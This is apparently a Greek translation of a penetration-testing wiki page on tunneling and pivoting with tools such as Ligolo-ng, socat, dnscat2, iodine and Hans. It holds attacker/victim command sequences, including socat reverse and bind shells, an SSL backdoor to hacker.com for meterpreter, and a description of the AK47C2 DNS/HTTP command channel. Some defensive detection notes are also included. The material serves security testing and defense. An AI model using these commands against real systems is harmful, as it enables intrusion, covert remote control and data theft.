```

### <span class="translation-source-anchor" id="egress-and-transport-details"></span>Εξερχόμενη κίνηση και λεπτομέρειες μεταφοράς

- Προσθέστε `-p http://user:pass@proxy:8080` στον πελάτη για να περάσετε από ρητά καθορισμένο διακομιστή μεσολάβησης HTTP. Χρησιμοποιήστε `socks5h://127.0.0.1:1080` σε πελάτες όπως το `curl` (ή ενεργοποιήστε τη χρήση διακομιστή μεσολάβησης DNS στην εφαρμογή), ώστε τα εσωτερικά ονόματα να επιλύονται πέρα από τη σήραγγα αντί να διαρρέουν στον τοπικό επιλυτή ονομάτων.<sup>[[52]](#references)</sup>
- Το `wss://` επιλέγει WebSocket με προστασία TLS. Ένας πελάτης `https://` επιλέγει HTTP/2, αλλά η προσωρινή αποθήκευση ή η μετατροπή σε HTTP/1 από αντίστροφους διακομιστές μεσολάβησης/CDN συχνά διακόπτει τη αμφίδρομη ροή· για τη δοκιμή αυτής της λειτουργίας, εκθέστε απευθείας τον διακομιστή wstunnel.<sup>[[52]](#references)</sup>
- Το `wts://` επιλέγει WebTransport μέσω QUIC. Εκκινήστε τον διακομιστή με `--enable-webtransport` (ή με URL ακρόασης `wts://`) και επιτρέψτε UDP στη θύρα ακρόασης. Αυτή η λειτουργία δεν μπορεί να διέλθει από συμβατικό διακομιστή μεσολάβησης HTTP `CONNECT`, επειδή ο συγκεκριμένος διακομιστής μεταφέρει TCP.<sup>[[52]](#references)</sup>

> [!WARNING]
> Το έργο upstream προειδοποιεί να μη θεωρείτε το ενσωματωμένο αυτοϋπογεγραμμένο πιστοποιητικό μέσο προστασίας της ιδιωτικότητας. Προτιμήστε ένα έγκυρο προσαρμοσμένο πιστοποιητικό μαζί με το `--tls-verify-certificate` (ή mTLS), διατηρήστε τους ακροατές διακομιστή μεσολάβησης στο loopback, εκτός αν η απομακρυσμένη πρόσβαση είναι σκόπιμη, και διοχετεύστε μέσω σήραγγας πρωτόκολλα που είναι ήδη ασφαλή όταν έχει σημασία η εμπιστευτικότητα.<sup>[[52]](#references)</sup>

## Ligolo-ng

[https://github.com/nicocha30/ligolo-ng](https://github.com/nicocha30/ligolo-ng)

Ο οδηγός γρήγορης εκκίνησης του Ligolo-ng περιγράφει μια διεπαφή TUN στον διακομιστή μεσολάβησης, επικύρωση του αποτυπώματος πιστοποιητικού για τον πράκτορα και ρύθμιση δρομολόγησης για το δίκτυο που διοχετεύεται μέσω σήραγγας.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="tunneling"></span>Διοχέτευση μέσω σήραγγας

```bash
# Start proxy server and automatically generate self-signed TLS certificates -- Attacker
sudo ./proxy -selfcert
# Create an interface named "ligolo" -- Attacker
interface_create --name "ligolo"
# Print the currently used certificate fingerprint -- Attacker
certificate_fingerprint
# Start the agent with certification validation -- Victim
./agent -connect <ip_proxy>:11601 -v -accept-fingerprint <fingerprint>
# Select the agent -- Attacker
session
1
# Start the tunnel on the proxy server -- Attacker
tunnel_start --tun "ligolo"
# Display the agent's network configuration -- Attacker
ifconfig
# Create a route to the agent's specified network -- Attacker
interface_add_route --name "ligolo" --route <network_address_agent>/<netmask_agent>
# Display the tun interfaces -- Attacker
interface_list
```

### <span class="translation-source-anchor" id="agent-binding-and-listening"></span>Σύνδεση και ακρόαση στον πράκτορα

Το Ligolo-ng μπορεί να προσθέσει ακροατές στον πράκτορα που προωθούν την κίνηση σε μια διεύθυνση στην πλευρά του διακομιστή μεσολάβησης, ενώ το δεσμευμένο εύρος `240.0.0.0/4` μπορεί να δρομολογηθεί για πρόσβαση σε υπηρεσίες τοπικές στον πράκτορα.<sup>[[18]](#references)[[19]](#references)</sup>

```bash
# Establish a tunnel from the proxy server to the agent
# Create a TCP listening socket on the agent (0.0.0.0) on port 30000 and forward incoming TCP connections to the proxy (127.0.0.1) on port 10000 -- Attacker
listener_add --addr 0.0.0.0:30000 --to 127.0.0.1:10000 --tcp
# Display the currently running listeners on the agent -- Attacker
listener_list
```

### <span class="translation-source-anchor" id="access-agents-local-ports"></span>Πρόσβαση στις τοπικές θύρες του πράκτορα

```bash
# Establish a tunnel from the proxy server to the agent
# Create a route to redirect traffic for 240.0.0.1 to the Ligolo-ng interface to access the agent's local services -- Attacker
interface_add_route --name "ligolo" --route 240.0.0.1/32
```

## Rpivot

[https://github.com/klsecservices/rpivot](https://github.com/klsecservices/rpivot)

Το Rpivot ξεκινά την αντίστροφη σήραγγα από το θύμα και εκθέτει έναν διακομιστή μεσολάβησης SOCKS4 στη διεύθυνση loopback του επιτιθέμενου· το README του περιγράφει επίσης διαπιστευτήρια διακομιστή μεσολάβησης NTLM και επιλογές κατακερματισμού.<sup>[[20]](#references)</sup>

```bash
attacker> python server.py --server-port 9999 --server-ip 0.0.0.0 --proxy-ip 127.0.0.1 --proxy-port 1080
```

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999
```

Προώθηση μέσω **διακομιστή μεσολάβησης NTLM**

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999 --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --password P@ssw0rd
```

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999 --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --hashes 9b9850751be2515c8231e5189015bbe6:49ef7638d69a01f26d96ed673bf50c45
```

## **Socat**

[https://github.com/andrew-d/static-binaries](https://github.com/andrew-d/static-binaries)

Το Socat συνδυάζει τύπους διευθύνσεων όπως `TCP-LISTEN`, `EXEC`, `SOCKS4A`, `OPENSSL` και `PROXY`· τα παρακάτω παραδείγματα συνδυάζουν αυτά τα τεκμηριωμένα άκρα σύνδεσης.<sup>[[21]](#references)</sup>

### <span class="translation-source-anchor" id="bind-shell"></span>Κέλυφος σύνδεσης

```bash
victim> socat TCP-LISTEN:1337,reuseaddr,fork EXEC:bash,pty,stderr,setsid,sigint,sane
attacker> socat FILE:`tty`,raw,echo=0 TCP4:<victim_ip>:1337
```

### <span class="translation-source-anchor" id="reverse-shell"></span>Αντίστροφο κέλυφος

```bash
attacker> socat TCP-LISTEN:1337,reuseaddr FILE:`tty`,raw,echo=0
victim> socat TCP4:<attackers_ip>:1337 EXEC:bash,pty,stderr,setsid,sigint,sane
```

### Port2Port

```bash
socat TCP4-LISTEN:<lport>,fork TCP4:<redirect_ip>:<rport> &
```

### <span class="translation-source-anchor" id="port2port-through-socks"></span>Port2Port μέσω SOCKS

```bash
socat TCP4-LISTEN:1234,fork SOCKS4A:127.0.0.1:google.com:80,socksport=5678
```

### <span class="translation-source-anchor" id="meterpreter-through-ssl-socat"></span>Meterpreter μέσω SSL Socat

```bash
#Create meterpreter backdoor to port 3333 and start msfconsole listener in that port
attacker> socat OPENSSL-LISTEN:443,cert=server.pem,cafile=client.crt,reuseaddr,fork,verify=1 TCP:127.0.0.1:3333
```

```bash
victim> socat.exe TCP-LISTEN:2222 OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|TCP:hacker.com:443,connect-timeout=5
#Execute the meterpreter
```

Μπορείτε να παρακάμψετε έναν **διακομιστή μεσολάβησης χωρίς έλεγχο ταυτότητας** με τον τεκμηριωμένο τύπο διεύθυνσης `PROXY` του socat, εκτελώντας αυτήν τη γραμμή αντί για την προηγούμενη στην κονσόλα του θύματος.<sup>[[21]](#references)</sup>

```bash
OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|PROXY:hacker.com:443,connect-timeout=5|TCP:proxy.lan:8080,connect-timeout=5
```

[https://funoverip.net/2011/01/reverse-ssl-backdoor-with-socat-and-metasploit/](https://funoverip.net/2011/01/reverse-ssl-backdoor-with-socat-and-metasploit/)

### <span class="translation-source-anchor" id="ssl-socat-tunnel"></span>Σήραγγα SSL Socat

Κονσόλα **/bin/sh**

Δημιουργήστε πιστοποιητικά και στις δύο πλευρές: στον πελάτη και στον διακομιστή

```bash
# Execute these commands on both sides
FILENAME=socatssl
openssl genrsa -out $FILENAME.key 1024
openssl req -new -key $FILENAME.key -x509 -days 3653 -out $FILENAME.crt
cat $FILENAME.key $FILENAME.crt >$FILENAME.pem
chmod 600 $FILENAME.key $FILENAME.pem
```

```bash
attacker-listener> socat OPENSSL-LISTEN:433,reuseaddr,cert=server.pem,cafile=client.crt EXEC:/bin/sh
victim> socat STDIO OPENSSL-CONNECT:localhost:433,cert=client.pem,cafile=server.crt
```

### <span class="translation-source-anchor" id="remote-port2port-1"></span>Απομακρυσμένο Port2Port

Συνδέστε την τοπική θύρα SSH (22) στη θύρα 443 του υπολογιστή του επιτιθέμενου

```bash
attacker> sudo socat TCP4-LISTEN:443,reuseaddr,fork TCP4-LISTEN:2222,reuseaddr #Redirect port 2222 to port 443 in localhost
victim> while true; do socat TCP4:<attacker>:443 TCP4:127.0.0.1:22 ; done # Establish connection with the port 443 of the attacker and everything that comes from here is redirected to port 22
attacker> ssh localhost -p 2222 -l www-data -i vulnerable #Connects to the ssh of the victim
```

## Plink.exe

Το Plink είναι το εργαλείο σύνδεσης γραμμής εντολών του PuTTY, με επιλογές προώθησης SSH παρόμοιες με το `ssh`.<sup>[[22]](#references)</sup>

Χρησιμοποιήστε κεφαλαίο `-P` για τη θύρα SSH. Το `-pw` διατηρείται για συμβατότητα, αλλά εκθέτει τον κωδικό πρόσβασης στη λίστα διεργασιών· προτιμήστε τον έλεγχο ταυτότητας με κλειδί ή το `-pwfile`, όπου είναι δυνατόν.<sup>[[22]](#references)[[23]](#references)</sup>

Καθώς αυτό το δυαδικό αρχείο θα εκτελεστεί στο θύμα και είναι πελάτης SSH, ανοίξτε την υπηρεσία SSH και τη θύρα για την αντίστροφη σύνδεση· το ακόλουθο χρησιμοποιεί το `-R` για να προωθήσει μια τοπικά προσβάσιμη θύρα στον υπολογιστή του επιτιθέμενου.<sup>[[22]](#references)</sup>

```bash
echo y | plink.exe -l <Our_valid_username> -pw <valid_password> [-P <port>] -R <port_ in_our_host>:<next_ip>:<final_port> <your_ip>
echo y | plink.exe -l root -pw password [-P 2222] -R 9090:127.0.0.1:9090 10.11.0.41 #Local port 9090 to out port 9090
```

## Windows netsh

### Port2Port

Χρησιμοποιήστε ένα περιβάλλον με τα απαιτούμενα δικαιώματα στον υπολογιστή κατά τη δημιουργία ή την αλλαγή μόνιμων κανόνων `portproxy`. Η Microsoft τεκμηριώνει τις μορφές προσθήκης, εμφάνισης και διαγραφής `v4tov4` που χρησιμοποιούνται παρακάτω.<sup>[[24]](#references)</sup>

```bash
netsh interface portproxy add v4tov4 listenaddress= listenport= connectaddress= connectport= protocol=tcp
# Example:
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=4444 connectaddress=10.10.10.10 connectport=4444
# Check the port forward was created:
netsh interface portproxy show v4tov4
# Delete port forward
netsh interface portproxy delete v4tov4 listenaddress=0.0.0.0 listenport=4444
```

### <span class="translation-source-anchor" id="deploying-portproxy-through-a-scheduled-task"></span>Ανάπτυξη του `portproxy` μέσω προγραμματισμένης εργασίας

Όταν υπάρχουν διαθέσιμα διαπιστευτήρια διαχειριστή, η απομακρυσμένη εκτέλεση μέσω του Χρονοδιαγράμματος εργασιών μπορεί να εγκαταστήσει έναν εγγενή κανόνα προώθησης χωρίς να απαιτείται η μεταφόρτωση ειδικού αναμεταδότη. Για παράδειγμα, το [Impacket `atexec`](../windows-hardening/lateral-movement/atexec.md) μπορεί να ρυθμίσει ένα σημείο αναπήδησης ώστε να ακούει στη θύρα TCP/443 και να αναμεταδίδει τη σύνδεση σε μια εσωτερική υπηρεσία SMB.<sup>[[57]](#references)[[58]](#references)</sup>

```bash
atexec.py 'DOMAIN/USER:PASSWORD'@<PIVOT> \
  'netsh interface portproxy add v4tov4 listenport=443 connectaddress=10.0.12.101 connectport=445'
```

Ο κανόνας είναι μόνιμος, επομένως απαριθμήστε τον με την εντολή `netsh interface portproxy show v4tov4` και καταργήστε τον ρητά μετά τη δοκιμή. Να θυμάστε ότι το `portproxy` παρέχει μόνο προώθηση· το τείχος προστασίας του υπολογιστή πρέπει επίσης να επιτρέπει τη θύρα ακρόασης.<sup>[[24]](#references)</sup>

## <span class="translation-source-anchor" id="source-gated-port-camouflage-with-windivert"></span>Απόκρυψη θύρας με βάση την πηγή μέσω WinDivert

Με δικαιώματα διαχειριστή για τη φόρτωση ενός προγράμματος οδήγησης πακέτων, ένα εμφύτευμα Windows μπορεί να διατηρεί τον listener του σε μια υψηλή τοπική θύρα, ενώ εμφανίζει μια υπάρχουσα θύρα υπηρεσίας σε έναν επιλεγμένο ελεγκτή. Στη σχεδίαση WinDivert που αναφέρθηκε, το εισερχόμενο φίλτρο ταίριαζε **και στα δύο** : τη δημόσια θύρα προορισμού TCP και μια διαμορφωμένη IP προέλευσης, άλλαζε τον προορισμό στον τοπικό listener της κερκόπορτας και άλλαζε τις θύρες προέλευσης εξερχόμενων πακέτων στη δημόσια θύρα υπηρεσίας. Σε αντίθεση με το `netsh portproxy` ή μια γενική [ανακατεύθυνση PortBender](../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md), αυτό το φίλτρο αφήνει τη δημόσια θύρα διαθέσιμη στη νόμιμη υπηρεσία για άλλες διευθύνσεις προέλευσης.<sup>[[68]](#references)</sup>

Το εμφύτευμα έλεγχε τις ανακατευθυνόμενες συνδέσεις για το `0x11223344`· μόνο οι συνεδρίες που ταίριαζαν έφταναν στην επεξεργασία εντολών. Προωθούσε τις συνεδρίες που δεν ταίριαζαν στην πραγματική υπηρεσία στη θύρα `127.0.0.1:<external_port>`, επομένως μια εσφαλμένη ενεργοποίηση δεν χρειάζεται να διακόψει τη λειτουργία της υπηρεσίας. Αυτό το μοτίβο απαιτεί το πρόγραμμα οδήγησης, έναν εσωτερικό ακροατή, φιλτράρισμα πηγής, **αμφίδρομη** αναδιαμόρφωση θυρών και μια λειτουργική εφεδρική διαδρομή· η αναδιαμόρφωση μόνο των εισερχόμενων πακέτων δεν θα διατηρούσε την αναμενόμενη εξωτερική θύρα στις απαντήσεις.<sup>[[68]](#references)</sup>

## <span class="translation-source-anchor" id="socksoverrdp--proxifier"></span>SocksOverRDP και Proxifier

Πρέπει να έχετε **πρόσβαση RDP στο σύστημα**.\
Λήψη:

Το SocksOverRDP χρησιμοποιεί δυναμικά εικονικά κανάλια απομακρυσμένης επιφάνειας εργασίας για τη μεταφορά μιας σύνδεσης SOCKS5 μέσω μιας υπάρχουσας συνεδρίας RDP· η πρόσθετη λειτουργική μονάδα του πελάτη ακούει στη διεύθυνση `127.0.0.1:1080`, ενώ το στοιχείο διακομιστή εκτελείται στον στόχο RDP.<sup>[[25]](#references)</sup>

1. [Δυαδικά αρχεία SocksOverRDP x64](https://github.com/nccgroup/SocksOverRDP/releases) - Αυτό το εργαλείο χρησιμοποιεί τα `Dynamic Virtual Channels` (`DVC`) της δυνατότητας Υπηρεσία απομακρυσμένης επιφάνειας εργασίας των Windows. Τα DVC είναι υπεύθυνα για τη **διοχέτευση πακέτων μέσω της σύνδεσης RDP**.
2. [Φορητό δυαδικό αρχείο Proxifier](https://www.proxifier.com/download/#win-tab)

Στον υπολογιστή-πελάτη, φορτώστε το **`SocksOverRDP-Plugin.dll`** ως εξής:

```bash
# Load SocksOverRDP.dll using regsvr32.exe
C:\SocksOverRDP-x64> regsvr32.exe SocksOverRDP-Plugin.dll
```

Τώρα μπορούμε να **συνδεθούμε** στο **θύμα** μέσω **RDP** χρησιμοποιώντας το **`mstsc.exe`**, και θα πρέπει να εμφανιστεί μια **προτροπή** που αναφέρει ότι το **πρόσθετο SocksOverRDP είναι ενεργοποιημένο** και ότι θα **ακούει** στη διεύθυνση **127.0.0.1:1080**.

**Συνδεθείτε** μέσω **RDP** και ανεβάστε και εκτελέστε στο μηχάνημα του θύματος το εκτελέσιμο αρχείο `SocksOverRDP-Server.exe`:

```
C:\SocksOverRDP-x64> SocksOverRDP-Server.exe
```

Τώρα, επιβεβαιώστε στο δικό σας μηχάνημα (του επιτιθέμενου) ότι η θύρα 1080 ακούει:

```
netstat -antb | findstr 1080
```

Τώρα μπορείτε να χρησιμοποιήσετε το [**Proxifier**](https://www.proxifier.com/) για να δρομολογήσετε την κίνηση μέσω αυτής της θύρας.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="rdp-virtual-channel-hunting"></span>Αναζήτηση σε εικονικά κανάλια RDP

Το [`rdp2tcp`](../network-services-pentesting/pentesting-rdp.md#rdp-virtual-channel-tunneling) είναι ένα ακόμη τούνελ εικονικού καναλιού RDP· το προεπιλεγμένο όνομα καναλιού του είναι `rdp2tcp`, αν και ο χειριστής μπορεί να επιλέξει διαφορετικό όνομα.<sup>[[56]](#references)</sup> Η δημιουργία και το κλείσιμο καναλιών καταγράφονται στο `Microsoft-Windows-RemoteDesktopServices-RdpCoreTS/Operational` με αναγνωριστικά συμβάντων **132** και **148**. Αναζητήστε το `rdp2tcp` και σπάνια ή τυχαία ονόματα καναλιών και, στη συνέχεια, συγκρίνετέ τα με αναμενόμενα κανάλια, όπως τα `XPSRD`, `cliprdr` και `Microsoft::Windows::RDS::DisplayControl`.<sup>[[58]](#references)</sup>

## <span class="translation-source-anchor" id="proxify-windows-gui-apps"></span>Δρομολόγηση εφαρμογών GUI των Windows μέσω διακομιστή μεσολάβησης

Μπορείτε να κάνετε τις εφαρμογές GUI των Windows να περιηγούνται μέσω διακομιστή μεσολάβησης χρησιμοποιώντας το [**Proxifier**](https://www.proxifier.com/).<sup>[[26]](#references)</sup>\
Στο **Profile -> Proxy Servers** , προσθέστε τη διεύθυνση IP και τη θύρα του διακομιστή SOCKS.\
Στο **Profile -> Proxification Rules** , προσθέστε το όνομα του προγράμματος που θέλετε να δρομολογήσετε μέσω διακομιστή μεσολάβησης και τις συνδέσεις προς τις διευθύνσεις IP που θέλετε να δρομολογούνται· οι κανόνες του Proxifier μπορούν να αντιστοιχίζουν εφαρμογές, κεντρικούς υπολογιστές προορισμού και θύρες.<sup>[[27]](#references)</sup>

## <span class="translation-source-anchor" id="tunnel-through-an-ntlm-proxy"></span>Δημιουργία τούνελ μέσω διακομιστή μεσολάβησης NTLM

Το εργαλείο που αναφέρθηκε προηγουμένως, το **Rpivot**, μπορεί να προωθεί την κίνηση μέσω διακομιστή μεσολάβησης που απαιτεί έλεγχο ταυτότητας NTLM. Το **OpenVPN** μπορεί επίσης να δρομολογήσει την κίνηση μέσω ενός τέτοιου διακομιστή, όταν έχει ρυθμιστεί με αρχείο ελέγχου ταυτότητας και τη μέθοδο NTLMv2· πρόκειται για διέλευση μέσω διακομιστή μεσολάβησης, όχι για παράκαμψη του ελέγχου ταυτότητάς του.<sup>[[20]](#references)[[28]](#references)</sup>

```bash
http-proxy <proxy_ip> 8080 <file_with_creds> ntlm2
```

### Cntlm

[http://cntlm.sourceforge.net/](http://cntlm.sourceforge.net/)

Το Cntlm πραγματοποιεί έλεγχο ταυτότητας σε ανάντη διακομιστές μεσολάβησης NTLM, εκθέτει τοπικές θύρες ακρόασης και μπορεί να αντιστοιχίσει μια τοπική θύρα τούνελ σε μια υπηρεσία προορισμού· οι πελάτες μπορούν στη συνέχεια να χρησιμοποιούν αυτήν την τοπική θύρα.<sup>[[29]](#references)</sup>\
Για παράδειγμα, προωθήστε τη θύρα 443

```
Username Alice
Password P@ssw0rd
Domain CONTOSO.COM
Proxy 10.0.0.10:8080
Tunnel 2222:<attackers_machine>:443
```

Τώρα, αν ρυθμίσετε, για παράδειγμα, την υπηρεσία **SSH** στο μηχάνημα του θύματος ώστε να ακούει στη θύρα 443, μπορείτε να συνδεθείτε σε αυτή μέσω της θύρας 2222 του επιτιθέμενου.<sup>[[29]](#references)</sup>\
Θα μπορούσατε επίσης να χρησιμοποιήσετε ένα **meterpreter** που συνδέεται στο localhost:443, ενώ ο επιτιθέμενος ακούει στη θύρα 2222.<sup>[[29]](#references)</sup>

## YARP

Το YARP (Yet Another Reverse Proxy) είναι το κιτ εργαλείων της Microsoft για αντίστροφους διακομιστές μεσολάβησης .NET. Μπορείτε να το βρείτε εδώ: [https://github.com/microsoft/reverse-proxy](https://github.com/microsoft/reverse-proxy).<sup>[[30]](#references)</sup>

## <span class="translation-source-anchor" id="dns-tunneling"></span>Δημιουργία τούνελ DNS

### <span class="translation-source-anchor" id="iodine"></span>Ιώδιο

[https://code.kryo.se/iodine/](https://code.kryo.se/iodine/)

Το Iodine δημιουργεί ένα τούνελ IPv4 μέσω ερωτημάτων DNS και χρησιμοποιεί διεπαφές TUN· η τεκμηριωμένη ρύθμιση απαιτεί τα απαραίτητα δικαιώματα για τη δημιουργία αυτών των διεπαφών και στα δύο άκρα.<sup>[[31]](#references)</sup>

```
attacker> iodined -f -c -P P@ssw0rd 1.1.1.1 tunneldomain.com
victim> iodine -f -P P@ssw0rd tunneldomain.com -r
#You can see the victim at 1.1.1.2
```

Η μεταφορά μέσω DNS έχει μεγαλύτερο επιπρόσθετο φόρτο από την απευθείας TCP και είναι συνήθως αργή· μπορείτε να δημιουργήσετε μια συμπιεσμένη σύνδεση SSH μέσω αυτού του τούνελ χρησιμοποιώντας:<sup>[[31]](#references)</sup>

```
ssh <user>@1.1.1.2 -C -c blowfish-cbc,arcfour -o CompressionLevel=9 -D 1080
```

### DNSCat2

[**Κατεβάστε το από εδώ**](https://github.com/iagox86/dnscat2).

Το Dnscat2 εγκαθιστά ένα κρυπτογραφημένο κανάλι εντολών και ελέγχου μέσω DNS· οι παρακάτω εντολές διακομιστή και πελάτη ακολουθούν την τεκμηριωμένη χρήση του.<sup>[[32]](#references)</sup>

Αν, αντίθετα, έχετε καταγραφή **μη κρυπτογραφημένης εξαγωγής δεδομένων DNSCat**, ανατρέξτε στην ενότητα [Αποκωδικοποίηση PCAP του DNSCat και ανάκτηση ροής](../generic-methodologies-and-resources/basic-forensic-methodology/pcap-inspection/dnscat-exfiltration.md). Αυτή η εγκληματολογική ροή εργασιών έχει διαφορετικές προϋποθέσεις από τη ρύθμιση μιας κρυπτογραφημένης σήραγγας.

```bash
attacker> ruby ./dnscat2.rb tunneldomain.com
victim> ./dnscat2 tunneldomain.com

# If using it in an internal network for a CTF:
attacker> ruby dnscat2.rb --dns host=10.10.10.10,port=53,domain=mydomain.local --no-cache
victim> ./dnscat2 --dns host=10.10.10.10,port=5353
```

#### <span class="translation-source-anchor" id="in-powershell"></span>**Στο PowerShell**

Μπορείτε να χρησιμοποιήσετε το [**dnscat2-powershell**](https://github.com/lukebaggett/dnscat2-powershell) για να εκτελέσετε ένα πρόγραμμα-πελάτη dnscat2 στο PowerShell· το αρχείο README τεκμηριώνει τις παραμέτρους του `Start-Dnscat2` που εμφανίζονται παρακάτω.<sup>[[33]](#references)</sup>

```
Import-Module .\dnscat2.ps1
Start-Dnscat2 -DNSserver 10.10.10.10 -Domain mydomain.local -PreSharedSecret somesecret -Exec cmd
```

#### <span class="translation-source-anchor" id="port-forwarding-with-dnscat"></span>**Προώθηση θυρών με το dnscat**

Η διαδραστική εντολή `listen` του Dnscat2 αντιστοιχίζει έναν τοπικό ακροατή σε έναν απομακρυσμένο κεντρικό υπολογιστή και θύρα.<sup>[[32]](#references)</sup>

```bash
session -i <sessions_id>
listen [lhost:]lport rhost:rport #Ex: listen 127.0.0.1:8080 10.0.0.20:80, this bind 8080port in attacker host
```

#### <span class="translation-source-anchor" id="change-proxychains-dns"></span>Αλλαγή DNS του proxychains

Το Proxychains-ng παρεμβάλλεται σε δυναμικά συνδεδεμένες συνδέσεις TCP και δεν μπορεί να μεταφέρει UDP ή ICMP· η διαμεσολάβηση DNS είναι ρυθμιζόμενη, επομένως ελέγξτε το εγκατεστημένο `proxychains.conf` και το βοηθητικό πρόγραμμα επίλυσης ονομάτων αντί να υποθέσετε ότι χρησιμοποιείται κάποιος σταθερός δημόσιος επιλυτής. Τα παλαιότερα σενάρια `proxyresolv` παρέχουν το `PROXY_DNS_SERVER` για την επιλογή επιλυτή· όταν απαιτούνται εσωτερικά ονόματα, χρησιμοποιήστε έναν επιλυτή στον οποίο υπάρχει πρόσβαση από το σημείο αναπήδησης.<sup>[[34]](#references)[[35]](#references)</sup>

## <span class="translation-source-anchor" id="tunnels-in-go"></span>Σήραγγες σε Go

[https://github.com/hotnops/gtunnel](https://github.com/hotnops/gtunnel)

### <span class="translation-source-anchor" id="custom-dns-txt--http-json-c2-ak47c2"></span>Προσαρμοσμένο C2 μέσω DNS TXT / HTTP JSON (AK47C2)

Ο παράγοντας Storm-2603 δημιούργησε ένα **διπλού καναλιού C2 («AK47C2»)** που καταχράται *μόνο* εξερχόμενη κίνηση **DNS** και **απλού HTTP POST** – δύο πρωτόκολλα που σπάνια αποκλείονται στα εταιρικά δίκτυα.<sup>[[2]](#references)</sup>

1. **Λειτουργία DNS (AK47DNS)**
   • Δημιουργεί ένα τυχαίο SessionID 5 χαρακτήρων (π.χ. `H4T14`).  
   • Προσθέτει στην αρχή `1` για *αιτήματα εργασιών* ή `2` για *αποτελέσματα* και συνενώνει διαφορετικά πεδία (σημαίες, SessionID, όνομα υπολογιστή).  
   • Κάθε πεδίο **κρυπτογραφείται με XOR χρησιμοποιώντας το κλειδί ASCII `VHBD@H`**, κωδικοποιείται σε δεκαεξαδική μορφή και συνενώνεται με τελείες – με κατάληξη, τέλος, στον τομέα που ελέγχει ο εισβολέας:

   ```text
   <1|2><SessionID>.a<SessionID>.<Computer>.update.updatemicfosoft.com
   ```

   • Τα αιτήματα χρησιμοποιούν το `DnsQuery()` για εγγραφές **TXT** (και ως εφεδρική επιλογή **MG**).  
   • Όταν η απόκριση υπερβαίνει τα 0xFF byte, η κερκόπορτα **κατακερματίζει** τα δεδομένα σε τμήματα των 63 byte και εισάγει τους δείκτες:
     `s<SessionID>t<TOTAL>p<POS>` ώστε ο διακομιστής C2 να μπορεί να τα αναδιατάξει.

2. **Λειτουργία HTTP (AK47HTTP)**
   • Δημιουργεί ένα περίβλημα JSON:
   ```json
   {"cmd":"","cmd_id":"","fqdn":"<host>","result":"","type":"task"}
   ```
   • Ολόκληρο το μπλοκ δεδομένων υποβάλλεται σε XOR με το `VHBD@H` → μετατρέπεται σε δεκαεξαδική μορφή → αποστέλλεται ως σώμα ενός **`POST /`** με κεφαλίδα `Content-Type: text/plain`.
   • Η απόκριση ακολουθεί την ίδια κωδικοποίηση και το πεδίο `cmd` εκτελείται με `cmd.exe /c <command> 2>&1`.

Σημειώσεις για την ομάδα Blue Team
• Αναζητήστε ασυνήθιστα **ερωτήματα TXT** των οποίων η πρώτη ετικέτα είναι μεγάλη και δεκαεξαδική και καταλήγουν πάντα σε έναν σπάνιο τομέα.  
• Ένα σταθερό κλειδί XOR ακολουθούμενο από ASCII-hex ανιχνεύεται εύκολα με YARA: `6?56484244?484` (το `VHBD@H` σε δεκαεξαδική μορφή).  
• Για HTTP, επισημάνετε σώματα αιτημάτων POST με τύπο text/plain που περιέχουν αποκλειστικά δεκαεξαδικούς χαρακτήρες και έχουν μήκος πολλαπλάσιο των δύο byte.

{{#note}}
Το κανάλι διατηρεί κάθε ετικέτα υποτομέα εντός του ορίου των 63 οκτάδων του DNS, αλλά η συμμόρφωση με το πρωτόκολλο από μόνη της δεν το καθιστά δυσδιάκριτο· οι σπάνιοι τομείς, οι μεγάλες δεκαεξαδικές ετικέτες και ο όγκος των ερωτημάτων εξακολουθούν να αποτελούν ενδείξεις ανίχνευσης.<sup>[[2]](#references)[[36]](#references)</sup>
{{#endnote}}

## <span class="translation-source-anchor" id="icmp-tunneling"></span>Σήραγγα ICMP

### <span class="translation-source-anchor" id="hans"></span>Χανς

[https://github.com/friedrich/hans](https://github.com/friedrich/hans)\
[https://github.com/albertzak/hanstunnel](https://github.com/albertzak/hanstunnel)

Το Hans τεκμηριώνει μια σήραγγα IPv4 μέσω ICMP, η οποία χρησιμοποιεί συσκευή TUN και αιτήματα ηχούς ICMP· η ρύθμιση απαιτεί επαρκή δικαιώματα για τη δημιουργία της διεπαφής.<sup>[[37]](#references)</sup>

```bash
./hans -v -f -s 1.1.1.1 -p P@ssw0rd #Start listening (1.1.1.1 is IP of the new vpn connection)
./hans -f -c <server_ip> -p P@ssw0rd -v
ping 1.1.1.100 #After a successful connection, the victim will be in the 1.1.1.100
```

### ptunnel-ng

[**Κατεβάστε το από εδώ**](https://github.com/utoni/ptunnel-ng.git).

Το ptunnel-ng μεταφέρει συνδέσεις TCP μέσω ICMP και χρησιμοποιεί τις παρακάτω επιλογές `-p`, `-l`, `-r` και `-R` για τον διακομιστή μεσολάβησης, τον τοπικό ακροατή, τον κεντρικό υπολογιστή προορισμού και τη θύρα προορισμού.<sup>[[38]](#references)</sup>

```bash
# Generate it
sudo ./autogen.sh

# Server -- victim (needs to be able to receive ICMP)
sudo ptunnel-ng
# Client - Attacker
sudo ptunnel-ng -p <server_ip> -l <listen_port> -r <dest_ip> -R <dest_port>
# Try to connect with SSH through ICMP tunnel
ssh -p 2222 -l user 127.0.0.1
# Create a socks proxy through the SSH connection through the ICMP tunnel
ssh -D 9050 -p 2222 -l user 127.0.0.1
```

## ngrok

Το [**ngrok**](https://ngrok.com/) είναι ένας παράγοντας για τη διάθεση τοπικών υπηρεσιών δικτύου στο διαδίκτυο μέσω ασφαλούς σήραγγας· το CLI του τεκμηριώνει τελικά σημεία HTTP, TCP και URL αρχείων, ενώ το όνομα κεντρικού υπολογιστή του εκτυπωμένου τελικού σημείου μπορεί να διαφέρει ανάλογα με το τελικό σημείο και τον λογαριασμό.<sup>[[39]](#references)</sup>

### <span class="translation-source-anchor" id="installation"></span>Εγκατάσταση

- Δημιουργία λογαριασμού: https://ngrok.com/signup
